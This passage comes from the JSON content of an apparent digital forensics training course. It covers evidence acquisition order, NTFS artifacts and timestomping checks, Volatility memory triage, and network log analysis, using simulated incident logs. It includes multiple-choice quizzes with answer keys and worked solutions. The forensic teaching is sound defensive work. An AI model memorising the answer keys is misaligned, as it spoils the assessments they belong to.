            "body": "2026-12-24T08:41:02Z  dc01  RAM captured  dc01-mem.raw\n2026-12-24T08:41:05Z  dc01  sha256 e3b0c442...b855 (dc01-mem.raw) recorded\n<span class=\"err\">2026-12-24T08:44:30Z  dc01  POWERED OFF  (disk imaged 08:52)</span>\n<span class=\"kw\">analyst: j.rivera   witness: m.okafor   form: IR-2026-118</span>\n<span class=\"cm\"># RAM first, then power-off, then bit-for-bit disk image with hashing</span>",
            "notes": "<p><span class=\"an\">Read</span>The log records what, when, who and how; and shows the correct order: memory before power-off, because encryption keys and live connections die with power. Every later analysis cites this entry when defending provenance.</p>"
          },
          "diagram": {
            "title": "Chain of custody",
            "svg": "<svg viewBox=\"0 0 720 170\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"20\" y=\"45\" width=\"120\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"80\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">acquire</text><line x1=\"140\" y1=\"67\" x2=\"205\" y2=\"67\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"210,67 200,62 200,72\" fill=\"hsl(217 32% 30%)\"/><rect x=\"210\" y=\"45\" width=\"120\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"270\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">hash + log</text><line x1=\"330\" y1=\"67\" x2=\"395\" y2=\"67\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"400,67 390,62 390,72\" fill=\"hsl(217 32% 30%)\"/><rect x=\"400\" y=\"45\" width=\"120\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"460\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">transfer</text><line x1=\"520\" y1=\"67\" x2=\"585\" y2=\"67\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"590,67 580,62 580,72\" fill=\"hsl(217 32% 30%)\"/><rect x=\"590\" y=\"45\" width=\"110\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"645\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">analyze</text></svg>"
          },
          "explain": "<div class=\"explain\"><h4>Core forensic rules</h4><ol><li><strong>Order of volatility</strong>: capture what vanishes fastest first: CPU/RAM and active network sockets -> disk images -> logs -> offline backups.</li><li><strong>Hash at acquisition</strong>: compute a SHA-256 hash the moment you acquire an image. Re-hashing later proves the evidence was never altered.</li><li><strong>Work on copies</strong>: write-protect the master image (using a hardware write-blocker for physical disks) and do all analysis on a verified copy.</li><li><strong>Chain of custody</strong>: log who collected the image, when (in UTC), where it was stored, its hash, and every person who accessed it.</li></ol><h4>Common traps</h4><ul><li>Watch out for empty-file hashes! SHA-256 <code>e3b0c442...</code> is the hash of a <strong>0-byte empty file</strong>, meaning the acquisition failed and you captured nothing.</li></ul></div>",
          "simple": {
            "title": "Acquire then prove",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"145\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">acquire</text><rect x=\"280\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"365\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">hash + log</text><rect x=\"500\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"585\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">analyze copy</text></svg>"
          },
          "recall": "Collect volatile data (RAM) before disk, hash immediately, analyze copies only, and maintain a strict chain of custody. Always check file size (e3b0c442 = 0 bytes).",
          "quiz": [
            {
              "q": "You arrive at a running file server with active encryption in progress. Which sequence preserves evidence best?",
              "o": [
                "Shut down immediately to freeze state, then image the disk",
                "Capture RAM and live network state, record hashes, then power off and image the disk",
                "Copy the Security event log to a USB stick and leave the server running",
                "Take a VM snapshot, then delete the original VM to save storage"
              ],
              "a": 1,
              "why": "Order of volatility: memory and live connections vanish at power-off; the disk persists and can be imaged afterward.",
              "d": {
                "0": "Shutting down first destroys the most volatile, most probative evidence; encryption keys, live connections, injected code; to preserve the least volatile; the order is exactly backwards.",
                "2": "Copying one log off a live system is neither complete nor clean; it disturbs the system, captures a fraction of the volatile state, and leaves the server running and encrypting.",
                "3": "A snapshot is a reasonable acquisition on virtualized hosts; but deleting the original afterwards destroys the thing you just preserved and the copy's provenance with it."
              }
            },
            {
              "q": "Prosecutors challenge your disk image months later. Which detail most directly defends its integrity?",
              "o": [
                "The date written on the evidence bag",
                "The SHA-256 hash recorded at acquisition matching the hash of the image you analyzed",
                "The make and model of the hardware write blocker",
                "A screenshot of the imaging tool's progress bar"
              ],
              "a": 1,
              "why": "Matching hashes prove the analyzed copy is the acquired data; hardware and paperwork support but do not demonstrate integrity.",
              "d": {
                "0": "Bag dates are part of the record but prove nothing verifiable about the bits; anyone can write a date; the hash is the checkable claim.",
                "2": "The write blocker matters for not altering the source; it cannot demonstrate that the copy you analyzed matches the acquisition months later; the hash comparison does.",
                "3": "A progress-bar screenshot proves the tool ran, not that the output matches what was analyzed; corroboration at best, and the matching hash subsumes it."
              }
            },
            {
              "q": "In the acquisition log, why does the 08:44:30 power-off entry matter?",
              "o": [
                "It proves the disk was imaged before shutdown",
                "It marks the boundary after which volatile evidence no longer exists; live-state analysis must rely on the earlier capture",
                "It shows the server's disks were encrypted at rest",
                "It invalidates the disk image taken afterward"
              ],
              "a": 1,
              "why": "The timestamp defines what evidence classes were still obtainable and when; it makes the RAM capture the sole witness for volatile state.",
              "d": {
                "0": "Imaging before shutdown is impossible by definition; power-off ends live state; the log records the sequence, it does not reverse it.",
                "2": "Disk encryption status is a separate fact discovered later; the power-off entry records an action taken, not a property of the disks.",
                "3": "The disk image taken after power-off remains fully valid; power-off ends volatile evidence, and the entry's value is marking exactly that boundary."
              }
            },
            {
              "q": "Your lab still offers MD5 for evidence hashing because it is faster. Applying the l1 crypto lesson on hash properties, what is the right policy for forensic imaging?",
              "o": [
                "MD5 is fine; collisions only matter to attackers, and evidence files are random data",
                "Use SHA-256: the l1 lesson is that a hash used for integrity must be collision-resistant in practice; MD5's practical collisions let an adversary substitute content with a matching hash, which is fatal when the hash is your integrity proof",
                "Hash with both MD5 and SHA-256; combining algorithms is always stronger than either alone",
                "Any hash works, because forensic images are too large to collide accidentally"
              ],
              "a": 1,
              "why": "The custody hash is an integrity claim you may have to defend in court; MD5's demonstrated collision attacks undermine exactly that claim, for negligible speed savings.",
              "d": {
                "0": "Collisions are constructed, not random; an adversary who knows you use MD5 can craft substituted evidence with a matching hash; randomness of the file is irrelevant to a chosen-prefix attack.",
                "2": "Concatenating hashes adds cost without repairing either; MD5's structural weakness remains inside the combined digest; standardize on one modern algorithm.",
                "3": "Collision resistance is about algorithm structure, not file size; large inputs do not resist chosen-prefix collisions; MD5 is broken as an integrity primitive regardless of input."
              }
            }
          ]
        },
        {
          "id": "disk",
          "title": "Disk forensics & Windows artifacts",
          "mins": 13,
          "puzzle": {
            "q": "The artifact shows svcupdt.exe created 03:11:47 in the MFT. The defense expert produces the file's $STANDARD_INFORMATION modified timestamp: 2026-11-02; two months earlier. 'The file existed in November,' they argue, 'so the USB timeline is fiction.' Both timestamps are genuine. What did the expert read, and what resolves the contradiction?",
            "hint": "NTFS keeps more than one timestamp set per file; and they are written by different hands.",
            "answer": "The expert read $STANDARD_INFORMATION, the timestamps applications can set freely; timestomping backdates exactly that attribute. The $FILE_NAME attribute is set by the kernel and much harder to fake; comparing the two is the standard anti-timestomping check. The contradiction dissolves: the November date is a claimed date, the 03:11 creation in the artifact's chain is the kernel-observed one. One artifact, two opinions; correlate before concluding."
          },
          "analogy": {
            "model": "NTFS timestamps are like a hotel's records: the front desk system ($FILE_NAME) logs when the keycard actually opened the door, while the in-room breakfast card ($STANDARD_INFORMATION) can be filled in by anyone holding the pen.",
            "breaks": "A hotel has one front desk with an audit trail; NTFS stores both timestamp sets in the same MFT record with no audit of who wrote which; and some legitimate software (installers, migration tools) also sets $SI intentionally. So a mismatch is a question, not an answer: it flags timestomping or legitimate software behavior, and only correlation with Prefetch, USN and event logs decides."
          },
          "practice": {
            "worked": "The artifact's causal chain, narrated: 03:10:00 USBSTOR first-seen; the device physically arrived. 03:11:47 MFT creation in Users/public/Downloads; a file landed on disk one minute after the stick. 03:12:01 Prefetch last-run, count 2; executed twice inside the first minute. Read alone, each is trivia; read as a sequence they reconstruct a person: insert, copy, run, run again. The analyst's discipline is ordering artifacts by what each reliably proves: USBSTOR for device presence, MFT for file creation, Prefetch for execution.",
            "step2": "Nearly finished: the chain is strong, but the defense asks whether the executable could have self-copied from the network instead. One judgment remains: name the two additional artifacts that discriminate USB-copy from network-download, and what each would show.",
            "step2sol": "USN journal: a local copy shows create-plus-data-write patterns tied to the interactive session, while browser or SMB downloads leave different sequences with intermediate names (.tmp, partial writes). LNK files and shellbags: a USB-originated copy usually leaves a shortcut or shellbag referencing the removable volume path (F:), which a network download never does.",
            "step3": "Half done: you must brief the timeline to the incident manager in five minutes. Finish: state the three-sentence timeline conclusion and the one caveat you must include to stay technically honest.",
            "step3sol": "Conclusion: at 03:10 a Kingston stick was attached; at 03:11 an unsigned binary was written to Downloads; by 03:12 it had executed twice; consistent with hands-on-keyboard activity by someone with physical or interactive access. Caveat: correlation shows sequence, not identity; the timeline proves the actions occurred in this order, not who performed them; tie to logon events before naming a person.",
            "blank": "Blank slate: given only an offline $MFT, a Prefetch folder and the SYSTEM and SOFTWARE hives from a suspected insider's workstation, write your full analysis runbook: which parser for each artifact, the correlation table you will build, and the two timestomping checks you will run before any timestamp enters the timeline."
          },
          "critique": {
            "brief": "An analyst's report draws this conclusion from the artifact. One inferential step quietly exceeds what three artifacts can support.",
            "code": "Timeline: USB 03:10, file created 03:11,\nrun twice by 03:12.\nCONCLUSION: Employee J. Smith copied and ran\nsvcupdt.exe from the Kingston stick at 03:11.\nRecommend HR action against J. Smith.",
            "fix": "The artifacts prove device arrival, file creation and execution; they do not identify a person: USBSTOR records the serial, not the hand; logon sessions tie activity to an account, and accounts are not people. Correct: conclude hands-on-keyboard activity consistent with physical access, then correlate logon events, RDP sessions or badge records before naming anyone. The broken assumption: that whoever inserted the device is whoever the workstation's interactive account belongs to."
          },
          "intro": "<p>Even after an attacker deletes a file or fakes its timestamps ('timestomping'), Windows leaves behind multiple independent disk artifacts. Cross-checking the <strong>$MFT</strong>, <strong>USN Journal</strong>, and <strong>Prefetch</strong> files lets you prove what ran, when it appeared, and whether timestamps were forged.</p>",
          "artifact": {
            "caption": "MFTECmd on $MFT + Prefetch + USBSTOR excerpt",
            "type": "log",
            "body": "MFTECmd.exe -f \"$MFT\" --csv out/\nRecord,FileName,ParentPath,Created0x10\n52112, svchost.exe,  Windows/System32,        2026-11-02 07:14:02\n<span class=\"err\">52987, svcupdt.exe,  Users/public/Downloads, 2026-12-23 03:11:47</span>\nPrefetch: SVCUPDT.EXE-9F2C1A.pf   run count 2   last run 2026-12-23 03:12:01\n<span class=\"err\">USBSTOR: Kingston DataTraveler serial 001CC0EC  first seen 2026-12-23 03:10:00</span>\n<span class=\"cm\"># unsigned binary in Downloads, created one minute after USB insertion, run twice</span>",
            "notes": "<p><span class=\"an\">Read</span>The timestamps chain into a story: USB at 03:10, file created at 03:11, executed twice by 03:12; the shape of a hand-copied dropper. MFT creation time plus Prefetch run count ties the artifact to an action, not just existence.</p>"
          },
          "explain": "<div class=\"explain\"><h4>High-value Windows disk artifacts</h4><ul><li><strong>$MFT (Master File Table)</strong>: tracks every file on NTFS, including two sets of timestamps: <code>$STANDARD_INFORMATION</code> (easy for attackers to spoof) and <code>$FILE_NAME</code> (updated only by the Windows kernel). If they disagree wildly, someone timestomped the file!</li><li><strong>USN Journal (<code>$UsnJrnl</code>)</strong>: a rolling log of file creations, renames, and deletions on the volume.</li><li><strong>Prefetch (<code>C:\\Windows\\Prefetch\\*.pf</code>)</strong>: proves a specific executable actually ran, showing run count and up to the last 8 execution timestamps.</li><li><strong>Registry / LNK / Shellbags</strong>: show recently opened files, folders, USB drives, and persistence Run keys.</li></ul><h4>Common traps</h4><ul><li>Never trust a single timestamp in isolation; always corroborate <code>$STANDARD_INFORMATION</code> against <code>$FILE_NAME</code>, Prefetch, and Event Logs.</li></ul></div>",
          "simple": {
            "title": "Files tell stories",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"45\" width=\"150\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"135\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">MFT</text><rect x=\"260\" y=\"45\" width=\"150\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"335\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">Prefetch</text><rect x=\"460\" y=\"45\" width=\"200\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"560\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">correlated story</text></svg>"
          },
          "recall": "Corroborate Windows artifacts: $MFT ($FN vs $SI exposes timestomping), USN Journal (file changes), and Prefetch (proof of execution).",
          "quiz": [
            {
              "q": "Which pair of observations in the artifact most strongly links the USB device to svcupdt.exe?",
              "o": [
                "The MFT record number and the file's created timestamp",
                "USBSTOR first-seen at 03:10 with svcupdt.exe created in Downloads at 03:11 and two Prefetch runs",
                "The Prefetch filename hash and the MFT sequence number",
                "The System32 timestamp and the run count of two"
              ],
              "a": 1,
              "why": "Device arrival followed one minute later by file creation and execution is a causal chain; record numbers and hashes identify artifacts but do not connect them.",
              "d": {
                "0": "Record numbers and timestamps identify and date the file; they say nothing about origin; the causal link needs device arrival preceding file creation, which only the USBSTOR-plus-MFT sequence shows.",
                "2": "A Prefetch hash and MFT sequence number are internal identifiers of two different artifacts; correlating them produces no evidentiary relationship between USB and execution.",
                "3": "The System32 timestamp belongs to a different file entirely, and a run count of two merely repeats what Prefetch already states; neither connects the device to the binary."
              }
            },
            {
              "q": "An attacker deletes their tooling and empties the Recycle Bin. Which artifact still proves the file existed?",
              "o": [
                "Windows Defender's scan history",
                "The $MFT record and USN journal entries for the deleted file",
                "The pagefile, which holds all deleted content",
                "Nothing; Prefetch is wiped automatically on deletion"
              ],
              "a": 1,
              "why": "MFT records and USN entries persist after deletion and Recycle Bin clearing; Prefetch survives deletions too, contradicting the last option.",
              "d": {
                "0": "Defender scan history is hit-or-miss and depends on detection; MFT and USN are structural records that exist for every file, detected or not; reach for the artifact that always exists.",
                "2": "The pagefile holds memory fragments, not a filesystem record of existence; it may contain file traces by accident, a far weaker claim than a filesystem record.",
                "3": "The option contradicts its own ending: Prefetch is precisely one of the artifacts that survives deletion; and the MFT/USN pair is the stronger, always-present witness."
              }
            },
            {
              "q": "Prefetch shows RUNDLL32.EXE executed 40 times in one night on a workstation with no software installs. What does that suggest?",
              "o": [
                "Windows Update ran overnight as a normal maintenance cycle",
                "Mass execution of a scripting host; consistent with a loader or lateral-movement tooling, warranting correlation with logon events",
                "The Prefetch file is corrupted and should be excluded",
                "The user launched a game that evening"
              ],
              "a": 1,
              "why": "rundll32 is a living-off-the-land execution host; anomalous volume plus no install activity pushes you toward logon and process-correlation next steps.",
              "d": {
                "0": "Windows Update runs from trusted system paths under installer prefetch names; 40 nightly rundll32 executions with no install activity does not match that profile; the anomaly is the volume plus the absent explanation.",
                "2": "A corrupted Prefetch file shows as absent or malformed; 40 coherent entries are not corruption; exclusion would discard exactly the signal worth chasing.",
                "3": "A game launch appears as the game's own executable plus a handful of rundll32 calls; not 40 in one night with no installs; the pattern fits tooling, not gaming."
              }
            },
            {
              "q": "The svcupdt.exe pattern (unsigned dropper in Downloads, run twice, no persistence yet) fits the l2 threats module's malware lifecycle stages. Which stage transition should your next artifact sweep look for, and which Windows artifacts witness it?",
              "o": [
                "Installation to initial infection; check the browser history",
                "Execution to persistence; sweep Run and RunOnce keys, scheduled tasks and services in the registry hives and task folder: the lifecycle's next move after a successful first run is staying resident, and those artifacts witness exactly that",
                "Command and control; check the firewall logs for port 4444",
                "Cleanup; verify the Recycle Bin is empty"
              ],
              "a": 1,
              "why": "A twice-run dropper that has not persisted yet is mid-lifecycle; autorun keys, scheduled tasks and services are where execution becomes persistence.",
              "d": {
                "0": "Browser history explains how a file might have arrived; but the artifact's evidence already indicates USB origin, and history says nothing about persistence, which is the lifecycle question asked.",
                "2": "C2 checking presumes persistence succeeded and guesses a port; sweeping for the persistence transition comes first in the lifecycle, and 4444 is an arbitrary pick.",
                "3": "Recycle Bin state reflects user deletion habits, not whether the dropper established persistence; wrong lifecycle stage entirely."
              }
            }
          ]
        },
        {
          "id": "memory",
          "title": "Memory forensics",
          "mins": 12,
          "puzzle": {
            "q": "You dump the two RWX regions from PID 4812 and run strings: the output is full of readable URLs, one IP address and; oddly; the text 'SentinelOne'. A teammate concludes: it is SentinelOne's own agent, false positive. Check the logic: what would the agent's own RWX regions be doing inside a svchost process, and what is the likelier explanation for the string?",
            "hint": "Injected code often carries strings about the tools that hunt it.",
            "answer": "A legitimate vendor agent runs as its own process; it does not inject RWX regions into svchost; that is exactly the suspicious pattern malfind flags. Strings naming security products inside injected shellcode are classic anti-analysis: the implant checks for, evades or reports on the EDR it found. The string is evidence of targeting, not of innocence; and the confirmatory test is simple: does PID 4812's image path match a real registered service, and does its network behavior match the vendor's known endpoints?"
          },
          "analogy": {
            "model": "Memory forensics is X-raying a suitcase at the airport: the passenger manifest (process list) says what claims to be aboard, but the X-ray (malfind, pool scans) shows what is physically packed; including the lead-lined box nobody declared.",
            "breaks": "X-ray images cannot lie about physical objects; memory is re-used constantly, so carving finds both live implants and the ghosts of freed objects; false positives are structural, which is why every malfind hit needs corroboration before it becomes a finding."
          },
          "practice": {
            "worked": "Triage order from the module's evidence, reasoning per step: pslist versus psscan delta first; the cheapest rootkit check, and the 61-versus-64 gap already suggests hidden processes. malfind second; svchost 4812 holds two private RWX regions; legit svchost code lives in mapped images, so private RWX is injected until proven otherwise. netscan third; the beacon to 198.51.100.7:443 every 30 seconds. Each step is ordered by cost against yield: list comparisons before region dumps before network pivoting.",
            "step2": "Nearly finished: you plan to dump the RWX regions. One judgment remains: before carving, which comparison about PID 4812 distinguishes 'injected into a legitimate process' from 'a forged process whose image path is fake', and what pattern from the pslist-versus-psscan lesson applies one level deeper?",
            "step2sol": "Compare the process's own DLL lists against pool-scanned DLLs (the ldrmodules-style check): a legitimate svchost's loaded modules appear in both views, while injected or forged processes show unlinked modules; the pslist-versus-psscan delta logic applied to DLLs. A svchost whose service registration and image path do not match the services registry is forged outright.",
            "step3": "Half done: injection and beaconing are confirmed on 4812. Finish the containment recommendation: what exactly do you isolate, what do you preserve first, and in what order; one sentence of justification each.",
            "step3sol": "Preserve before isolating: full RAM capture, hashed and logged; keys, injected code and live sockets exist only there. Then network-isolate the host without powering it off: cutting the C2 channel while keeping the machine up preserves the injected process for live triage. Then image disk for the dropper trail. Power-off comes last; it destroys the artifacts that make this a memory case.",
            "blank": "Blank slate: you have mem.raw from a host whose EDR was tampered with 20 minutes before capture. Write the complete Volatility work plan; plugin order with a one-line purpose each; that a second analyst could follow to independently confirm or refute your finding."
          },
          "critique": {
            "brief": "A junior analyst documents the svchost finding this way. One sentence quietly assigns the wrong burden of proof.",
            "code": "malfind flagged svchost.exe PID 4812 with two\nPAGE_EXECUTE_READWRITE private regions.\nConclusion: likely benign; svchost hosts many\nservices and RWX is common in modern runtimes.\nNo further action recommended.",
            "fix": "The conclusion inverts the heuristic's logic: the default for private RWX in svchost is suspicious-until-proven-legitimate, because legitimate service code is image-backed (RX); modern runtimes JIT inside their own dedicated processes with documented allocations, not anonymous private regions in a shared host. Correct: dump and analyze the regions; a finding needs its burden carried, not assumed away. The broken assumption: because some processes legitimately contain RWX, this one probably does."
          },
          "intro": "<p>Fileless malware, injected code, and plaintext credentials often exist <strong>only in RAM</strong> and never touch disk. Capturing a live memory dump before powering off lets tools like <strong>Volatility</strong> uncover hidden processes, injected executable memory, and active C2 connections.</p>",
          "artifact": {
            "caption": "vol -f mem.raw windows.malfind --dump-dir out/",
            "type": "terminal",
            "body": "Volatility Foundation Volatility 3 Framework 2.5.0\nPID     Process    Start    End        Protection\n<span class=\"err\">4812    svchost.exe  0x1d40000  0x1d8ffff  PAGE_EXECUTE_READWRITE</span>\n<span class=\"err\">4812    svchost.exe  0x21b0000  0x21fffff  PAGE_EXECUTE_READWRITE</span>\n<span class=\"cm\"># svchost with two private RWX regions is injected code, not service hosting</span>",
            "notes": "<p><span class=\"an\">Read</span>RWX private memory in a legit service host is the malfind signature. Next pivot: windows.netscan for the same PID's outbound connections; the C2 domain usually sits one command away.</p>"
          },
          "diagram": {
            "title": "Triage order of volatility",
            "svg": "<svg viewBox=\"0 0 720 170\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"20\" y=\"45\" width=\"120\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"80\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">RAM</text><line x1=\"140\" y1=\"67\" x2=\"205\" y2=\"67\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"210,67 200,62 200,72\" fill=\"hsl(217 32% 30%)\"/><rect x=\"210\" y=\"45\" width=\"140\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"280\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">net state</text><line x1=\"350\" y1=\"67\" x2=\"415\" y2=\"67\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"420,67 410,62 410,72\" fill=\"hsl(217 32% 30%)\"/><rect x=\"420\" y=\"45\" width=\"120\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"480\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">disk</text><line x1=\"540\" y1=\"67\" x2=\"595\" y2=\"67\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"600,67 590,62 590,72\" fill=\"hsl(217 32% 30%)\"/><rect x=\"600\" y=\"45\" width=\"100\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"650\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">archive</text></svg>"
          },
          "explain": "<div class=\"explain\"><h4>Essential Volatility memory checks</h4><ul><li><strong><code>pslist</code> vs. <code>psscan</code></strong>: <code>pslist</code> walks the OS's active process list; <code>psscan</code> scans raw RAM for process structures. A process in <code>psscan</code> that is missing from <code>pslist</code> was deliberately unlinked (hidden) by a rootkit.</li><li><strong><code>malfind</code></strong>: hunts for memory regions marked <strong>RWX</strong> (Read-Write-Execute) with no backing file on disk, a top indicator of process injection (like reflective DLL or shellcode injection).</li><li><strong><code>netscan</code></strong>: lists active and recently closed TCP/UDP sockets tied to PIDs, exposing C2 server IPs.</li><li><strong><code>cmdline</code> &amp; <code>dlllist</code></strong>: shows the exact command-line arguments and loaded DLLs for each process.</li></ul><h4>Common traps</h4><ul><li>Remember JIT compilers (like browsers, .NET, or Java) legitimately use RWX memory; always inspect the dumped bytes and parent process before calling an RWX region malware.</li></ul></div>",
          "simple": {
            "title": "RAM is the witness",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"145\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">dump RAM</text><rect x=\"280\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"365\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">Volatility</text><rect x=\"500\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"585\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">RWX finding</text></svg>"
          },
          "recall": "Dump RAM before shutdown. Compare pslist vs psscan for hidden processes, use malfind for injected RWX memory, and netscan for active C2 sockets.",
          "quiz": [
            {
              "q": "IR arrives on-site. The server is still running and encryption is in progress. What do you capture first?",
              "o": [
                "A full disk image; it holds the ransomware binary",
                "RAM and live network state; keys and C2 connections live only there",
                "The backup NAS configuration",
                "A screenshot of Task Manager for the report"
              ],
              "a": 1,
              "why": "Order of volatility: memory and live connections die at power-off; the disk persists and can be imaged afterward.",
              "d": {
                "0": "A disk image is the alibi, not the confession; the ransomware binary on disk survives power-off, while the keys and live C2 in memory do not; capture order follows volatility, not file importance.",
                "2": "The backup NAS configuration is neither volatile nor on the compromised host; it preserves nothing about the running intrusion and burns first-responder minutes.",
                "3": "A Task Manager screenshot is a manual, lossy sketch of the process list; nothing hashed, a fraction of the state; it documents the triage, it does not replace the capture."
              }
            },
            {
              "q": "In the artifact, why does PAGE_EXECUTE_READWRITE on private svchost regions justify deeper analysis?",
              "o": [
                "svchost always maps RWX sections for JIT compilation",
                "Legitimate service hosts rarely self-inject executable private memory; it indicates shellcode or a reflective-loaded module",
                "RWX regions indicate memory corruption that needs patching",
                "The protection flag means the process is a Windows update"
              ],
              "a": 1,
              "why": "The flag combination plus process context is the injection heuristic; legit svchost images are RX-backed, not private RWX.",
              "d": {
                "0": "The claim is backwards: JIT compilation belongs to runtimes in their own processes with image-backed or specifically-allocated regions; svchost's legitimate footprint is mapped DLL images, which is why the flag is notable here.",
                "2": "RWX regions are an injection or exploitation artifact, not a patching signal; memory corruption needs no persistent RWX regions, and 'patch it' is not a triage conclusion.",
                "3": "The protection flag says nothing about update mechanisms; Windows Update runs in its own service processes with normal image-backed mappings."
              }
            },
            {
              "q": "pslist shows 61 processes but psscan returns 64. What does the delta suggest?",
              "o": [
                "Three kernel threads pslist always excludes",
                "Three processes were unlinked from the active list; a rootkit or stealth technique worth pool-tag analysis",
                "Memory capture compression lost three process headers",
                "pslist requires admin rights and missed protected processes"
              ],
              "a": 1,
              "why": "Pool-scanning walks raw structures, so processes hidden by list-unlinking still appear; the classic anti-stealth check.",
              "d": {
                "0": "pslist excludes nothing of the sort; it walks the full active task list; the delta between list-walking and pool-scanning is the point, and kernel threads are not the difference.",
                "2": "Compression damage would corrupt structures across the whole capture, not selectively remove exactly three processes while both plugins otherwise agree; the specific delta pattern is meaningful, and pool-tag analysis confirms it.",
                "3": "pslist reads kernel structures from the dump; admin rights on the live box are irrelevant post-capture; protected-process visibility is a different mechanism and does not explain a clean three-process delta."
              }
            },
            {
              "q": "Your SIEM (l2 security operations) received an EDR alert for 'memory modification in svchost' on this host 36 hours before the IR ticket. Applying the alert-pipeline lesson from l2, which question should the post-incident review ask first?",
              "o": [
                "Was the EDR agent version current at alert time",
                "Why did a confirmed-true alert sit for 36 hours; the l2 lesson is that detection value is realized only through triage ownership and SLA; review the queue, not the sensor",
                "Which ATT&CK technique ID was assigned to the alert",
                "Should svchost memory alerts be tuned down to reduce noise"
              ],
              "a": 1,
              "why": "A true alert that changed nothing is a response failure, not a detection failure; the pipeline review starts at triage latency and ownership, exactly where the same gap appears in red team findings.",
              "d": {
                "0": "Agent currency affects detection quality, but the alert fired and was true; the sensor did its job; the 36-hour silence is a process question, and that is where the loss occurred.",
                "2": "Taxonomy matters for metrics and hunting, but tagging the alert changes nothing about why it sat untriaged; the review question is operational, not classificatory.",
                "3": "Tuning down the one alert class that correctly fired on a real intrusion would deepen the blind spot; the failure was downstream of the alert, not its volume."
              }
            }
          ]
        },
        {
          "id": "network",
          "title": "Network & log forensics, timelines",
          "mins": 13,
          "puzzle": {
            "q": "The conn.log shows 215,836 bytes uploaded to 198.51.100.7:443 over 44 seconds. Your teammate calls it normal HTTPS; encrypted, cannot see anything, moving on. But the dns.log two lines above it shows two NXDOMAIN answers for updatex.example-payments.top. If the traffic is unreadable, why did the malware bother with DNS at all; and what does that sequencing tell you the encrypted channel really is?",
            "hint": "Malware that hardcodes its C2 still tries to look like software that resolves names.",
            "answer": "The failed lookups come first as camouflage: the implant attempted its lookalike domain (to blend with legitimate update traffic), got NXDOMAIN twice, and fell back to its hardcoded IP; the resolver-bypass signature this module teaches. The 44-second session with steady upload is then highly consistent with C2 exfiltration, not browsing. Encryption hides content; it does not hide the decision to bypass resolution, which happened in the clear."
          },
          "analogy": {
            "model": "Network forensics is reading a city through traffic cameras: you cannot see inside the cars (encrypted payloads), but license plates, routes, timing and repeated patterns tell you who meets whom, how often and how regularly.",
